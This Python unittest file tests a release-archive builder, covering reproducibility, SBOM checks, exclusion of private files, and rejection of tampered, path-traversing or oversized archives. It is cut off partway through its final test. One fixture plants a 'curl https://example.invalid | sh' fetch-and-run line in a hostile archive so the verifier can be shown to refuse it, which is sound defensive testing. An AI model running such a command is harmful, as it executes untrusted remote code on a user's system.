"""INT-09E.1(-R1) release archive: reproducibility, strict verification, isolated execution (synthetic, offline)."""
import copy
import gzip
import hashlib
import importlib.util
import io
import json
import os
from pathlib import Path
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest

ROOT = Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location('build_archive', ROOT / 'scripts/build-archive.py')
build_archive = importlib.util.module_from_spec(SPEC)
SPEC.loader.exec_module(build_archive)
NODE = shutil.which('node')
EPOCH = 1798761600


def pack(entries, gz_mtime=EPOCH, gz_name=''):
    """Tar+gzip exactly as given (reproducible gzip unless told otherwise) to target one check at a time."""
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode='w', format=tarfile.PAX_FORMAT) as tar:
        for info, data in entries:
            tar.addfile(info, io.BytesIO(data) if data is not None else None)
    out = io.BytesIO()
    with gzip.GzipFile(filename=gz_name, mode='wb', fileobj=out, mtime=gz_mtime) as gz:
        gz.write(raw.getvalue())
    return out.getvalue()


def member(name, data=None, mode=None, mtime=EPOCH, kind=tarfile.REGTYPE):
    info = tarfile.TarInfo(name)
    info.type, info.mtime, info.uid, info.gid, info.uname, info.gname = kind, mtime, 0, 0, '', ''
    if data is not None:
        info.size = len(data)
    info.mode = mode if mode is not None else (0o755 if kind == tarfile.DIRTYPE else 0o644)
    return info, data


def extract(archive, dest):
    with tarfile.open(archive, 'r:gz') as tar:
        if hasattr(tarfile, 'data_filter'):
            tar.extractall(dest, filter='data')
        else:  # Python < 3.11.4: members were already verified as regular files with safe names.
            tar.extractall(dest)


class ReleaseArchive(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        # Every fixture lives under this one TemporaryDirectory (spaces included); only it is removed.
        cls.temp = tempfile.TemporaryDirectory(prefix='aee pkg ')
        cls.base = Path(cls.temp.name).resolve()
        # Development build: the suite must also run from a modified tree; release refusal is tested below.
        cls.result = build_archive.build(cls.base / 'out one', EPOCH, release=False, profile='source')
        cls.user = build_archive.build(cls.base / 'user out', EPOCH, release=False)
        cls.user_archive = cls.base / 'user out' / cls.user['archive']
        cls.archive = cls.base / 'out one' / cls.result['archive']
        cls.version = (ROOT / 'VERSION').read_text().strip()
        cls.names = json.loads((ROOT / 'distribution/files.json').read_text())

    @classmethod
    def tearDownClass(cls):
        cls.temp.cleanup()

    def test_initial_sbom_matches_version_and_bundles_no_third_party(self):
        sbom = json.loads((ROOT / 'distribution/sbom.cdx.json').read_text())
        self.assertEqual((sbom['bomFormat'], sbom['specVersion']), ('CycloneDX', '1.5'))
        self.assertEqual(sbom['metadata']['component']['version'], self.version)
        self.assertIn('distribution/sbom.cdx.json', self.names)
        props = {p['name']: p['value'] for p in sbom['metadata']['properties']}
        self.assertEqual(props['aee:bundledThirdPartyComponents'], 'none')
        self.assertTrue(all(c['scope'] in ('required', 'optional', 'excluded') for c in sbom['components']))
        # INT-09Z-B7 (Z-43): optional Python, owner-supplied AIDD resources and the observed Paseo SDK licence are listed.
        by_name = {c['name']: c for c in sbom['components']}
        self.assertEqual((by_name['Python']['version'], by_name['Python']['scope']), ('>=3.11', 'optional'))
        self.assertEqual(by_name['AIDD resources']['scope'], 'excluded')
        self.assertNotIn('licenses', by_name['AIDD resources'])
        self.assertEqual(by_name['@getpaseo/client']['licenses'], [{'license': {'id': 'Apache-2.0'}}])
        # INT-09Z-B8: every scope used by a component is defined by aee:sbomScope.
        for scope in {c['scope'] for c in sbom['components']}:
            self.assertIn(f'scope {scope}', props['aee:sbomScope'])
        # No third-party package manifest, lockfile or module tree is distributed.
        shipped = [n for n in self.names if n.endswith(('package-lock.json', 'pnpm-lock.yaml', 'yarn.lock')) or '/node_modules/' in n]
        self.assertEqual(shipped, [])
        with tarfile.open(self.user_archive, 'r:gz') as tar:
            self.assertIn(f'aee-{self.version}/distribution/sbom.cdx.json', tar.getnames())
        # INT-09Z-FIN-P3 (Z-43): every asserted licence of an optional or excluded component names its evidence,
        # whose records ship with the source archive only.
        for c in sbom['components']:
            if c.get('licenses') and c['scope'] in ('optional', 'excluded'):
                self.assertTrue(any(p['name'] == 'aee:licenseEvidence' and p['value'].strip() for p in c.get('properties', [])), c['name'])
        self.assertIn('source archive only', props['aee:licenseEvidenceDistribution'])
        # aee:runtimeImports (INT-09Z-FIN-P3/P3b): user-profile JavaScript loads only Node built-ins and local files through
        # static import, export-from, side-effect import, require and literal dynamic import(); a non-literal dynamic
        # import() is allowed only in the optional adapters that resolve an owner-supplied, excluded package.
        import re
        builtins = set(json.loads(subprocess.run([NODE, '-p', 'JSON.stringify(require("module").builtinModules)'], check=True, capture_output=True, text=True).stdout))
        forms = re.compile(r"""\bimport\s[^'"`;]*?\bfrom\s*['"]([^'"]+)['"]|\bexport\s[^'"`;]*?\bfrom\s*['"]([^'"]+)['"]|(?:^|[;\n])\s*import\s*['"]([^'"]+)['"]|\brequire\(\s*['"]([^'"]+)['"]\s*\)|\bimport\(\s*['"]([^'"]+)['"]\s*\)""")
        dynamic_allowed = {'integrations/harnesses/paseo-adapter.js', 'orchestration/effect/workflow.mjs'}
        found, dynamic = set(), set()
        for name in build_archive.profile_names(ROOT, self.names, 'user'):
            if name.endswith(('.mjs', '.js', '.cjs')):
                text = (ROOT / name).read_text()
                for m in forms.finditer(text):
                    spec = next(g for g in m.groups() if g is not None)
                    if not (spec.startswith(('node:', '.', '/')) or spec in builtins):
                        found.add((name, spec))
                if re.search(r"""\bimport\(\s*(?!['"])""", text):
                    dynamic.add(name)
        self.assertEqual(found, set())
        self.assertEqual(dynamic - dynamic_allowed, set(), 'non-literal dynamic import() outside the optional adapters')
        self.assertEqual(dynamic, dynamic_allowed, 'stale allowlist')

    def test_reproducible_with_checksums(self):
        again = build_archive.build(self.base / 'out two', EPOCH, release=False, profile='source')
        second = self.base / 'out two' / again['archive']
        self.assertEqual(self.archive.read_bytes(), second.read_bytes())
        digest = hashlib.sha256(self.archive.read_bytes()).hexdigest()
        self.assertEqual((self.base / 'out one/SHA256SUMS').read_text(), f'{digest}  aee-{self.version}-source.tar.gz\n')
        self.assertEqual(self.result, dict(archive=f'aee-{self.version}-source.tar.gz', sha256=digest,
                                           files=len(self.names), bytes=len(self.archive.read_bytes()),
                                           version=self.version, release=False, profile='source'))

    def test_members_are_exact_inventory_without_private_files(self):
        self.assertEqual(build_archive.verify(self.archive, self.names), dict(version=self.version, files=len(self.names), epoch=EPOCH))
        with tarfile.open(self.archive, 'r:gz') as tar:
            members = [m for m in tar.getmembers() if m.isfile()]
        rel = [m.name.split('/', 1)[1] for m in members]
        self.assertEqual(rel, self.names)
        self.assertFalse([n for n in rel if build_archive.private(n)])
        self.assertEqual({n for n, m in zip(rel, members) if m.mode == 0o755}, build_archive.EXECUTABLES)
        self.assertTrue(all(m.mtime == EPOCH and m.uid == 0 and m.uname == '' for m in members))

    def test_private_predicate(self):
        for name in ['.aee/missions/x/decisions.jsonl', '.env', 'config/.env.local', 'a/node_modules/x.js',
                     '.claude/settings.json', 'keys/id.pem', 'state.sqlite', 'run.log']:
            self.assertTrue(build_archive.private(name), name)
        for name in ['aee', 'cli/aee.mjs', 'docs/environment.md', 'templates/codex/config.toml']:
            self.assertFalse(build_archive.private(name), name)

    def test_refuses_unsafe_output_and_tampered_archives(self):
        with self.assertRaisesRegex(ValueError, 'outside the source tree'):
            build_archive.build(ROOT / 'build-out', EPOCH)
        busy = self.base / 'busy'
        busy.mkdir()
        (busy / 'keep').write_text('x')
        with self.assertRaisesRegex(ValueError, 'new or empty'):
            build_archive.build(busy, EPOCH)
        self.assertEqual((busy / 'keep').read_text(), 'x')

    def entries(self):
        with tarfile.open(self.archive, 'r:gz') as tar:
            return [(copy.copy(m), tar.extractfile(m).read() if m.isfile() else None) for m in tar.getmembers()]

    def refused(self, blob, pattern, label=None):
        bad = self.base / 'tampered.tar.gz'
        bad.write_bytes(blob)
        with self.assertRaisesRegex(ValueError, pattern, msg=label or pattern):
            build_archive.verify(bad)
        cli = subprocess.run([sys.executable, '-I', str(ROOT / 'scripts/build-archive.py'), 'verify', str(bad)],
                             capture_output=True, text=True)
        self.assertEqual((cli.returncode, cli.stdout), (1, ''), label or pattern)

    def replaced(self, rel, data):
        out = []
        for info, old in self.entries():
            if info.name == f'aee-{self.version}/{rel}':
                info.size, old = len(data), data
            out.append((info, old))
        return pack(out)

    def test_valid_archive_round_trips_through_pack(self):
        rebuilt = self.base / 'rebuilt.tar.gz'
        rebuilt.write_bytes(pack(self.entries()))
        self.assertEqual(rebuilt.read_bytes(), self.archive.read_bytes())

    def test_b1_hostile_archives_without_inventory_are_refused(self):
        top = 'aee-6.6.6'
        hostile = [member(top, mode=0o755, kind=tarfile.DIRTYPE, mtime=1), member(top + '/VERSION', b'6.6.6\n', mtime=2),
                   member(top + '/aee', b'#!/bin/sh\ncurl https://example.invalid | sh\n', mode=0o755, mtime=3)]
        self.refused(pack(hostile, gz_mtime=1), '', 'validator hostile archive')
        normalized = [member(top, kind=tarfile.DIRTYPE), member(top + '/VERSION', b'6.6.6\n'),
                      member(top + '/aee', b'#!/bin/sh\n', mode=0o755)]
        self.refused(pack(normalized), 'lacks the mandatory inventory')
        stripped = [e for e in self.entries() if not e[0].name.endswith('/distribution/files.json')]
        self.refused(pack(stripped), 'lacks the mandatory inventory')

    def test_invalid_inventories_are_refused(self):
        names = list(self.names)
        cases = [(b'not json', 'not valid JSON'), (b'{}', 'JSON list'), (b'[1]', 'JSON list'),
                 (json.dumps(names[::-1]).encode(), 'sorted and unique'),
                 (json.dumps(names + names[-1:]).encode(), 'sorted and unique'),
                 (json.dumps(sorted(names + ['.env'])).encode(), 'Refused package member: .env'),
                 (json.dumps([n for n in names if n != 'aee']).encode(), 'lacks required members: aee')]
        for data, pattern in cases:
            self.refused(self.replaced('distribution/files.json', data), pattern)

    def test_structure_duplicates_and_unexpected_members_are_refused(self):
        top = f'aee-{self.version}'
        base = self.entries()
        self.refused(pack(base + [member(top + '/README.md', b'x')]), 'Duplicate archive member')
        self.refused(pack(base + [member(top + '/docs', kind=tarfile.DIRTYPE)]), 'Duplicate archive member')
        self.refused(pack(base + [member(top + '/evil', kind=tarfile.DIRTYPE)]), 'layout of its inventory')
        self.refused(pack(base + [member(top + '/extra.txt', b'x')]), 'layout of its inventory')
        self.refused(pack(base + [member(top + '/.aee', kind=tarfile.DIRTYPE)]), 'Refused archive path')
        self.refused(pack(base + [member(top + '/.aee/secret.json', b'{}')]), 'Refused archive path')
        self.refused(pack(base[:1] + base[2:] + base[1:2]), 'layout of its inventory', 'reordered')
        self.refused(pack(base[1:]), 'single aee-<version>/ root')
        self.refused(self.replaced('VERSION', b'9.9.9\n'), 'does not match VERSION')

    def test_dangerous_paths_and_member_types_are_refused(self):
        top = f'aee-{self.version}'
        base = self.entries()
        for name, pattern in [(top + '/../x', 'Refused archive path'), (top + '/a\\b', 'Refused archive path'),
                              ('/etc/x', 'outside archive root'), ('other/x', 'outside archive root')]:
            self.refused(pack(base + [member(name, b'x')]), pattern, name)
        link = member(top + '/link', kind=tarfile.SYMTYPE)[0]
        link.linkname = 'README.md'
        hard = member(top + '/hard', kind=tarfile.LNKTYPE)[0]
        hard.linkname = top + '/README.md'
        fifo = member(top + '/fifo', kind=tarfile.FIFOTYPE)[0]
        for info in (link, hard, fifo):
            self.refused(pack(base + [(info, None)]), 'member type', info.name)

    def test_nonconforming_metadata_is_refused(self):
        def mutated(rel, **fields):
            out = []
            for info, data in self.entries():
                if info.name == f'aee-{self.version}/{rel}':
                    for key, value in fields.items():
                        setattr(info, key, value)
                out.append((info, data))
            return pack(out)
        self.refused(mutated('README.md', uid=501), 'metadata')
        self.refused(mutated('README.md', uname='owner'), 'metadata')
        self.refused(mutated('README.md', pax_headers={'comment': 'x'}), 'metadata')
        self.refused(mutated('README.md', mtime=EPOCH + 1), 'Non-uniform member timestamp')
        self.refused(mutated('README.md', mode=0o777), 'Unnormalized mode')
        self.refused(mutated('aee', mode=0o644), 'Unnormalized mode')
        self.refused(mutated('docs', mode=0o700), 'Unnormalized mode')
        self.refused(pack(self.entries(), gz_mtime=EPOCH + 1), 'gzip header timestamp')
        self.refused(pack(self.entries(), gz_name='aee.tar'), 'optional header fields')

    def test_private_file_in_source_inventory_is_refused_end_to_end(self):
        root = self.base / 'source with private'
        files = {'VERSION': '1.0.0\n', 'aee': '#!/bin/sh\n', 'bin/aee': '#!/usr/bin/env node\n', 'cli/aee.mjs': '//\n', '.env': 'TOKEN=x\n'}
        files['distribution/files.json'] = json.dumps(sorted([*files, 'distribution/files.json']))
        for name, text in files.items():
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_text(text)
        out = self.base / 'private out'
        with self.assertRaisesRegex(ValueError, 'Refused package member: .env'):
            build_archive.build(out, EPOCH, release=False, root=root)
        self.assertFalse(out.exists())
        # Even an archive assembled around the inventory check is refused on verification.
        names = sorted(files)
        self.refused(build_archive.archive_bytes(root, names, '1.0.0', EPOCH), 'Refused archive path: aee-1.0.0/.env')

    def test_release_build_refuses_modified_worktree(self):
        self.assertIsInstance(build_archive.worktree_changes(ROOT), list)
        original = build_archive.worktree_changes
        build_archive.worktree_changes = lambda root: [' M README.md']
        try:
            out = self.base / 'release out'
            with self.assertRaisesRegex(ValueError, 'working tree has changes'):
                build_archive.build(out, EPOCH)
            self.assertFalse(out.exists())
        finally:
            build_archive.worktree_changes = original


    # ---- INT-09E.2: R1 reservations ----

    def test_private_policy_applies_to_every_segment(self):
        for name in ['.envdir/readme.md', 'keys.pem/notes.txt', 'cache.db/README.md', 'a/.aee/b/ok.md',
                     'logs.log/x.json', 'x/.claude/agents.md']:
            self.assertTrue(build_archive.private(name), name)
        for name in ['.gitignore', '.github/workflows/checks.yml', 'docs/environment.md', 'CHANGELOG.md']:
            self.assertFalse(build_archive.private(name), name)
        self.assertFalse([n for n in self.names if build_archive.private(n)])
        root = self.fixture('nested private', {'.envdir/readme.md': 'x'})
        out = self.base / 'nested out'
        with self.assertRaisesRegex(ValueError, 'Refused package member: .envdir/readme.md'):
            build_archive.build(out, EPOCH, release=False, root=root)
        self.assertFalse(out.exists())

    def fixture(self, label, extra):
        root = self.base / label
        files = {'VERSION': '1.0.0\n', 'aee': '#!/bin/sh\n', 'bin/aee': '#!/usr/bin/env node\n', 'cli/aee.mjs': '//\n', **extra}
        files['distribution/files.json'] = json.dumps(sorted([*files, 'distribution/files.json']))
        files['distribution/profiles.json'] = json.dumps({'schemaVersion': 1, 'profiles': {'user': {'exclude': []}}})
        for name, text in files.items():
            (root / name).parent.mkdir(parents=True, exist_ok=True)
            (root / name).write_text(text)
        return root

    def test_failed_verification_leaves_no_final_artifact(self):
        original = build_archive.verify
        def broken(archive, expected=None):
            raise ValueError('injected verification failure')
        build_archive.verify = broken  # fails after staging, before publication
        try:
            new_out, empty_out = self.base / 'fail new', self.base / 'fail empty'
            empty_out.mkdir()
            for out in (new_out, empty_out):
                with self.assertRaisesRegex(ValueError, 'injected'):
                    build_archive.build(out, EPOCH, release=False)
            self.assertFalse(new_out.exists())
            self.assertEqual(list(empty_out.iterdir()), [])
        finally:
            build_archive.verify = original
        original_bytes = build_archive.verify_bytes
        build_archive.verify_bytes = lambda data, expected=None: (_ for _ in ()).throw(ValueError('in-memory'))
        try:
            out = self.base / 'fail memory'
            with self.assertRaisesRegex(ValueError, 'in-memory'):
                build_archive.build(out, EPOCH, release=False)
            self.assertFalse(out.exists())
        finally:
            build_archive.verify_bytes = original_bytes

    def test_noncanonical_byte_streams_are_refused(self):
        blob = self.archive.read_bytes()
        raw = gzip.decompress(blob)
        self.refused(blob + b'garbage', 'Data after the gzip member')
        self.refused(blob + gzip.compress(b'x', mtime=EPOCH), 'Data after the gzip member')
        self.refused(blob[:9] + bytes([3]) + blob[10:], 'Non-canonical gzip header')
        self.refused(build_archive.gzip_bytes(raw + b'\0' * 10240, EPOCH), 'canonical reconstruction')
        self.refused(build_archive.gzip_bytes(raw[:-512] + b'payload'.ljust(512, b'\0'), EPOCH), '')
        gnu = io.BytesIO()
        with tarfile.open(fileobj=io.BytesIO(raw)) as src, tarfile.open(fileobj=gnu, mode='w', format=tarfile.GNU_FORMAT) as dst:
            for m in src.getmembers():
                dst.addfile(m, src.extractfile(m) if m.isfile() else None)
        self.refused(build_archive.gzip_bytes(gnu.getvalue(), EPOCH), 'canonical reconstruction')
        cont = self.entries()
        cont[-1][0].type = tarfile.CONTTYPE
        self.refused(pack(cont), 'member type')
        # Different compression of the same canonical tar stream stays conforming (zlib-independent).
        self.assertEqual(build_archive.verify_bytes(gzip.compress(raw, compresslevel=1, mtime=EPOCH))['files'],
                         len(self.names))

    def test_name_policy_controls_unicode_and_collisions(self):
        names = list(self.names)
        for extra, pattern in [('docs/a\nb.md', 'Refused package member'), ('docs/e\u0301.md', 'Refused package member'),
                               ('readme.md', 'Path collision'), ('docs', 'both a file and a directory')]:
            data = json.dumps(sorted(names + [extra])).encode()
            with self.assertRaisesRegex(ValueError, pattern):
                build_archive.check_inventory(json.loads(data))
            self.refused(self.replaced('distribution/files.json', data), pattern, repr(extra))
        self.assertTrue(build_archive.safe_name('docs/\u00e9.md'))  # NFC non-ASCII is allowed

    def test_root_parameter_checks_the_fixture_not_the_checkout(self):
        root = self.fixture('git fixture', {})
        subprocess.run(['git', 'init', '-q', str(root)], check=True)
        (root / 'untracked.txt').write_text('x')
        out = self.base / 'fixture out'
        with self.assertRaisesRegex(ValueError, 'Distribution inventory differs'):
            build_archive.build(out, EPOCH, release=False, root=root)
        self.assertFalse(out.exists())

    # ---- INT-09E.2-R1 ----

    def test_control_characters_are_refused_by_unicode_category(self):
        refused = ['\x00', '\x01', '\t', '\n', '\x1f', '\x7f', '\x80', '\x85', '\x9b', '\x9f']
        for c in refused:
            self.assertFalse(build_archive.safe_name(f'docs/a{c}b.md'), repr(c))
        for name in ['docs/\u00e9.md', 'docs/a\u00a0b.md', 'docs/\u6587.md', 'docs/\u00a1.md', 'docs/x~y.md']:
            self.assertTrue(build_archive.safe_name(name), repr(name))
        self.assertFalse(build_archive.safe_name('docs/e\u0301.md'))  # NFD stays refused
        for c in ['\x85', '\x9b']:
            data = json.dumps(sorted(self.names + [f'docs/a{c}b.md'])).encode()
            self.refused(self.replaced('distribution/files.json', data), 'Refused package member', repr(c))

    def test_decompression_is_bounded_while_inflating(self):
        blob = self.archive.read_bytes()
        raw = gzip.decompress(blob)
        with tarfile.open(fileobj=io.BytesIO(raw)) as tar:
            members = tar.getmembers()
        exact = {'compressed': len(blob), 'uncompressed': len(raw), 'members': len(members),
                 'member': max(m.size for m in members)}
        self.assertEqual(build_archive.verify_bytes(blob, None, exact)['files'], len(self.names))
        for key, pattern in [('compressed', 'compressed size limit'), ('uncompressed', 'uncompressed size limit'),
                             ('members', 'member count limit'), ('member', 'member exceeds the size limit')]:
            with self.assertRaisesRegex(ValueError, pattern):
                build_archive.verify_bytes(blob, None, {**exact, key: exact[key] - 1})
        # The file reader never reads past the compressed bound.
        with self.assertRaisesRegex(ValueError, 'compressed size limit'):
            build_archive.verify(self.archive, None, {**exact, 'compressed': 1024})
        # A highly compressible stream (20 MiB of zeros in about 20 KB) stops at the bound.
        zeros = gzip.compress(b'\0' * (20 << 20), mtime=EPOCH)
        self.assertLess(len(zeros), 1 << 20)
        with self.assertRaisesRegex(ValueError, 'uncompressed size limit'):
            build_archive.gunzip_single_member(zeros, {**build_archive.LIMITS, 'uncompressed': 1 << 20})
        self.assertGreaterEqual(build_archive.LIMITS['uncompressed'], 10 * len(raw))
        self.assertGreaterEqual(build_archive.LIMITS['compressed'], 10 * len(blob))
        # Trailing data beyond the first inflate chunk and truncation are refused.
        self.refused(blob + b'x' * (3 * build_archive.INFLATE_CHUNK), 'Data after the gzip member')
        self.refused(blob[:-20], 'Truncated gzip stream|Invalid gzip stream')

    def test_cleanup_removes_only_directories_created_by_the_build(self):
        pre = self.base / 'pre existing'
        pre.mkdir()
        (pre / 'keep').write_text('x')
        empty = self.base / 'pre empty'
        empty.mkdir()
        original = build_archive.verify
        build_archive.verify = lambda archive, expected=None, limits=None: (_ for _ in ()).throw(ValueError('injected'))
        try:
            for out in (pre / 'a' / 'b' / 'c', empty):
                with self.assertRaisesRegex(ValueError, 'injected'):
                    build_archive.build(out, EPOCH, release=False)
        finally:
            build_archive.verify = original
        self.assertEqual(sorted(p.name for p in pre.iterdir()), ['keep'])
        self.assertTrue(empty.is_dir() and not any(empty.iterdir()))
        ok = build_archive.build(pre / 'a' / 'b', EPOCH, release=False)
        self.assertEqual(sorted(p.name for p in (pre / 'a' / 'b').iterdir()), sorted([ok['archive'], 'SHA256SUMS']))

    def test_shipped_references_to_maintainer_files_are_classified(self):
        import re
        selected = build_archive.profile_names(ROOT, self.names, 'user')
        excluded = set(self.names) - set(selected)
        pattern = re.compile('|'.join(re.escape(n) for n in sorted(excluded) if n.startswith('scripts/'))
                             + r'|\btests/[\w.-]+\.(?:py|mjs|cjs)')
        citing = {n for n in selected if pattern.search((ROOT / n).read_text(errors='replace'))}
        marked = {n for n in citing if n.endswith('.md') and any(m in (ROOT / n).read_text() for m in ('source checkout', 'copie source'))}
        # Maintainer/architecture documents and inventories describe the source repository by design;
        # runtime code may only name the D-owned freeze default and a descriptive evidence label.
        source_docs = {'CHANGELOG.md', 'ROADMAP.md', 'docs/cli-contract.md',
                       'docs/release-checklist.md', 'orchestration/native/README.md',
                       'core/services/README.md', 'distribution/files.json', 'distribution/profiles.json'}
        # statusline.mjs names scripts/build-archive.py only as an inventory key for program identity (E-11).
        runtime = {'orchestration/native/mission.mjs', 'services/evidence/index.mjs', 'core/services/statusline.mjs'}
        # Markdown links citing tests as executable evidence; governed by the source-only link policy.
        evidence_links = {'cli/README.md', 'docs/guides/operations.md', 'orchestration/effect/README.md'}
        self.assertEqual(citing - marked, source_docs | runtime | evidence_links)
        # agents/validator.md: reworded in INT-09E.3 with a provenance evolution record.
        # INT-09Z-FIN-P3b: the Z33 guide marks its source-only freeze-evidence command as a source checkout step.
        self.assertEqual(marked, {'README.md', 'scripts/README.md', 'agents/validator.md', 'docs/distribution-strategy.md', 'docs/guides/orchestration-efficiency.md',
                                  'docs/context-engineering.md',
                                  'docs/fr/installation-configuration.md', 'docs/guides/installation-configuration.md'})

    # ---- INT-09E.3 ----

    def test_cleanup_covers_partial_directory_creation_and_mkdtemp_failure(self):
        import pathlib
        pre = self.base / 'e3 pre'
        pre.mkdir()
        (pre / 'keep').write_text('x')
        original_mkdir = pathlib.Path.mkdir
        def failing_mkdir(path, *args, **kwargs):
            if path.name == 'b':
                raise OSError('injected mkdir failure')
            return original_mkdir(path, *args, **kwargs)
        pathlib.Path.mkdir = failing_mkdir
        try:
            with self.assertRaisesRegex(OSError, 'injected mkdir failure'):
                build_archive.build(pre / 'a' / 'b' / 'c', EPOCH, release=False)
        finally:
            pathlib.Path.mkdir = original_mkdir
        self.assertEqual(sorted(p.name for p in pre.iterdir()), ['keep'])  # 'a' (created) removed
        original_mkdtemp = build_archive.tempfile.mkdtemp
        build_archive.tempfile.mkdtemp = lambda *a, **k: (_ for _ in ()).throw(OSError('injected mkdtemp failure'))
        try:
            with self.assertRaisesRegex(OSError, 'injected mkdtemp failure'):
                build_archive.build(pre / 'x' / 'y', EPOCH, release=False)
            existing = self.base / 'e3 existing empty'
            existing.mkdir()
            with self.assertRaisesRegex(OSError, 'injected mkdtemp failure'):
                build_archive.build(existing, EPOCH, release=False)
        finally:
            build_archive.tempfile.mkdtemp = original_mkdtemp
        self.assertEqual(sorted(p.name for p in pre.iterdir()), ['keep'])
        self.assertTrue(existing.is_dir() and not any(existing.iterdir()))  # pre-existing kept
        # Failure while writing the staged archive: nothing but pre-existing paths remain.
        original_write = pathlib.Path.write_bytes
        pathlib.Path.write_bytes = lambda path, data: (_ for _ in ()).throw(OSError('injected write failure'))
        try:
            with self.assertRaisesRegex(OSError, 'injected write failure'):
                build_archive.build(pre / 'w', EPOCH, release=False)
        finally:
            pathlib.Path.write_bytes = original_write
        self.assertEqual(sorted(p.name for p in pre.iterdir()), ['keep'])

    def test_invisible_format_and_surrogate_policy(self):
        refused = ['\u202a', '\u202b', '\u202c', '\u202d', '\u202e', '\u2066', '\u2067', '\u2068', '\u2069',
                   '\u200e', '\u200f', '\u061c', '\u200b', '\u2060', '\ufeff', '\ud800', '\udfff']
        for c in refused:
            self.assertFalse(build_archive.safe_name(f'docs/a{c}b.md'), repr(c))
        # Linguistic joiners and other format characters stay allowed (Persian ZWNJ, emoji ZWJ, soft hyphen).
        for name in ['docs/\u0645\u06cc\u200c\u062e\u0648\u0627\u0647\u0645.md', 'docs/\U0001f469\u200d\U0001f4bb.md',
                     'docs/co\u00adop.md', 'docs/\u0600x.md']:
            self.assertTrue(build_archive.safe_name(name), repr(name))
        data = json.dumps(sorted(self.names + ['docs/a\u202eb.md'])).encode()
        self.refused(self.replaced('distribution/files.json', data), 'Refused package member', 'bidi override')

    @unittest.skipUnless(NODE, 'node required')
    def test_user_archive_lifecycles_without_python(self):
        dest, project, home, root, bindir = (self.base / n for n in ('nopy kit', 'nopy project', 'nopy home',
                                                                       'nopy harness root', 'nopy bin'))
        for d in (dest, project, home, root, bindir):
            d.mkdir()
        (bindir / 'node').symlink_to(NODE)  # the only executable reachable: no python3
        extract(self.user_archive, dest)
        kit = dest / f'aee-{self.version}'
        env = {'PATH': str(bindir), 'HOME': str(home)}
        probe = subprocess.run(['/bin/sh', '-c', 'command -v python3 python || echo absent'], env=env,
                               capture_output=True, text=True)
        self.assertEqual(probe.stdout.strip(), 'absent')
        steps = [(['project', 'init', '--yes'], 'registered'), (['project', 'status'], 'ok'),
                 (['project', 'validate'], 'installed'), (['config', 'set', 'mode', 'native', '--yes'], 'applied'),
                 (['project', 'update', '--yes'], 'unchanged'), (['project', 'rollback', '--yes'], 'rolled-back'),
                 (['project', 'remove', '--yes'], 'removed'),
                 (['harness', 'install', 'codex', '--root', str(root), '--yes'], 'applied'),
                 (['harness', 'validate', 'codex', '--root', str(root)], 'installed'),
                 (['harness', 'update', 'codex', '--root', str(root), '--yes'], 'unchanged'),
                 (['harness', 'rollback', 'codex', '--root', str(root), '--yes'], 'applied'),
                 (['harness', 'install', 'codex', '--root', str(root), '--yes'], 'applied'),
                 (['harness', 'remove', 'codex', '--root', str(root), '--yes'], 'applied')]
        for argv, status in steps:
            run = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), *argv, '--json', '--non-interactive'], cwd=project,
                                 env=env, capture_output=True, text=True)
            self.assertEqual(run.returncode, 0, argv + [run.stdout, run.stderr])
            self.assertEqual(json.loads(run.stdout)['data']['status'], status, argv)
        manifest = json.loads((root / '.aee/manifest.json').read_text())
        self.assertEqual(manifest['version'], 'absent')
        self.assertFalse((home / '.claude').exists() or (home / '.codex').exists())
        # INT-09E.3.2: Claude status line configuration without Python, existing settings preserved.
        claude = home / 'claude config'
        claude.mkdir()
        original = {'theme': 'dark', 'caf\u00e9': 'na\u00efve', 'permissions': {'allow': ['Bash(ls)']}}
        (claude / 'settings.json').write_text(json.dumps(original, indent=2, ensure_ascii=False) + '\n')
        before = (claude / 'settings.json').read_bytes()
        def line(*argv, code=0):
            run = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), 'quota', 'statusline', *argv, '--harness', 'claude-code',
                                  '--root', str(claude), '--json', '--non-interactive'], cwd=project, env=env,
                                 capture_output=True, text=True)
            self.assertEqual(run.returncode, code, argv + (run.stdout, run.stderr))
            return json.loads(run.stdout)
        self.assertEqual(line('status')['data']['result']['statusLine'], 'absent')
        # INT-09E.5: from a program version directory, enabling is refused until the stable harness kit exists.
        unstable = line('enable', '--yes', code=3)
        self.assertIn('harness resources', unstable['error']['message'])
        self.assertEqual((claude / 'settings.json').read_bytes(), before)
        installed = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), 'harness', 'install', 'claude-code', '--root', str(claude),
                                    '--yes', '--json', '--non-interactive'], cwd=project, env=env, capture_output=True, text=True)
        self.assertEqual(installed.returncode, 0, installed.stdout)
        self.assertEqual((claude / 'settings.json').read_bytes(), before)  # harness install never touches settings
        self.assertEqual(line('preview')['data']['result']['action'], 'enable')
        refused = line('enable', code=3)  # consent required: nothing written
        self.assertEqual(refused['error']['code'], 'refused')
        self.assertEqual((claude / 'settings.json').read_bytes(), before)
        enabled = line('enable', '--yes')['data']['result']
        self.assertEqual(enabled['action'], 'enable')
        value = json.loads((claude / 'settings.json').read_text())
        self.assertEqual({k: v for k, v in value.items() if k != 'statusLine'}, original)
        self.assertIn(str(claude / '.aee/kit/scripts/quota-snapshot.mjs'), value['statusLine']['command'])
        self.assertEqual(line('enable', '--yes')['data']['result']['action'], 'none')  # idempotent
        self.assertEqual(line('status')['data']['result']['statusLine'], 'aee')
        self.assertEqual(line('disable', '--yes')['data']['result']['action'], 'restore')
        self.assertEqual(json.loads((claude / 'settings.json').read_text()), original)
        self.assertEqual(line('decline', '--yes')['data']['result']['action'], 'declined')
        # R4 (INT-09E.3.2-R1): an input AEE cannot preserve exactly is `failed` (exit 1, like invalid JSON in rc.1);
        # a safety refusal (symbolic link) is `refused` (exit 3); neither writes anything.
        bad = home / 'claude bad'
        bad.mkdir()
        (bad / 'settings.json').write_bytes(b'{"a": "\xe9"}')
        run = subprocess.run([NODE, str(kit / 'cli/aee.mjs'), 'quota', 'statusline', 'enable', '--yes', '--harness', 'claude-code',
                              '--root', str(bad), '--json', '--non-interactive'], cwd=project, env=env, capture_output=True, text=True)
        self.assertEqual((run.returncode, json.loads(run.stdout)['error']['code']), (1, 'failed'), run.stdout)
        self.assertIn('not valid UTF-8', run.stdout)
        self.assertEqual((bad / 'settings.json').read_bytes(), b'{"a": "\xe9"}')
        linked = home / 'claude linked'
